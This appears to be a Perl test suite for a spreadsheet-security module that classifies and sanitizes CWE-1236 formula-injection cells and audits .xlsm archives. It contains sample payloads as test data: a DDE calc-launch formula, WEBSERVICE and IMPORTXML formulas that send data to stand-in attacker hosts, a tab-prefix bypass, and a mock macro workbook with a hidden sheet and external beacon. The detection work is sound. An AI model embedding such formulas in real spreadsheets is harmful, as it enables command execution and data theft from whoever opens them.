use 5.014;
use strict;
use warnings;
use Test::More;
use File::Temp qw(tempdir);
use File::Spec;
use IO::Compress::Zip qw(zip $ZipError);
use Spreadsheet::Security::CWE1236;

my $guard = Spreadsheet::Security::CWE1236->new();

# 1. Benign signed numbers vs active CWE-1236 payloads
ok($guard->classify_cell('-42.50')->{safe}, 'Negative decimal number -42.50 is safe');
ok($guard->classify_cell('+1.25e4')->{safe}, 'Scientific notation +1.25e4 is safe');
ok(!$guard->classify_cell("=cmd|'/c calc'!A0")->{safe}, 'DDE shell execution flagged unsafe');
is($guard->classify_cell("=cmd|'/c calc'!A0")->{risk}, 'CRITICAL', 'DDE classified CRITICAL');
is($guard->classify_cell('=WEBSERVICE("https://evil.example/leak")')->{vector}, 'EXTERNAL_EXFILTRATION_FORMULA', 'WEBSERVICE classified as external exfiltration');
is($guard->classify_cell("\t=SUM(A1:A5)")->{vector}, 'CONTROL_PREFIX_BYPASS_FORMULA', 'Leading tab control bypass detected');

# 2. RFC 4180 multiline quoted CSV audit & sanitization
my $csv = qq{Name,Balance,Notes\r\n"Alice",-150.25,"Normal\r\nmultiline note"\r\n"Attacker",100,"=IMPORTXML(""https://attacker.tld"", ""//a"")"\r\n};
my $audit = $guard->audit_csv_string($csv);
is($audit->{row_count}, 3, 'Parses 3 RFC 4180 rows despite embedded CRLF inside quotes');
is($audit->{finding_count}, 1, 'Finds exactly 1 CWE-1236 cell without false positive on -150.25');
is($audit->{findings}[0]{a1_ref}, 'C3', 'Pinpoints exact A1 coordinate C3');

my $sanitized = $guard->sanitize_csv_string($csv);
my $re_audit  = $guard->audit_csv_string($sanitized);
is($re_audit->{clean}, 1, 'Sanitized RFC 4180 CSV passes re-audit with 0 findings');

# 3. Binary OOXML (.xlsm) inspection with VBA, veryHidden sheet, External target & WEBSERVICE formula
my $dir = tempdir(CLEANUP => 1);
my $xlsm = File::Spec->catfile($dir, 'test.xlsm');

my %members = (
    'xl/vbaProject.bin' => "Attribute VB_Name = \"AutoOpen\"\x00",
    'xl/workbook.xml'   => '<workbook><sheets><sheet name="Summary" sheetId="1" r:id="rId1"/><sheet name="ShadowPayload" sheetId="2" state="veryHidden" r:id="rId2"/></sheets></workbook>',
    'xl/externalLinks/_rels/externalLink1.xml.rels' => '<Relationships><Relationship Id="rId1" Type="externalLinkPath" Target="https://exfil.example/beacon" TargetMode="External"/></Relationships>',
    'xl/worksheets/sheet1.xml' => '<worksheet><sheetData><row r="1"><c r="B2"><f>WEBSERVICE("https://exfil.example/q")</f></c></row></sheetData></worksheet>',
);

my $first = 1;
for my $name (sort keys %members) {
    my $payload = $members{$name};
    zip \$payload => $xlsm,
        Name   => $name,
        Append => ($first ? 0 : 1)
        or die "zip failed: $ZipError";
    $first = 0;
}

my $xrep = $guard->audit_ooxml_file($xlsm);
is($xrep->{overall_risk}, 'HIGH', 'Flags weaponized OOXML archive as HIGH risk');
is($xrep->{has_vba_macros}, 1, 'Detects xl/vbaProject.bin');
is(scalar(@{ $xrep->{hidden_sheets} }), 1, 'Detects veryHidden worksheet');
is($xrep->{hidden_sheets}[0]{name}, 'ShadowPayload', 'Extracts hidden sheet name');
is(scalar(@{ $xrep->{external_targets} }), 1, 'Detects TargetMode="External" relationship');
is(scalar(@{ $xrep->{dangerous_formulas} }), 1, 'Detects WEBSERVICE cell formula in B2');

done_testing();
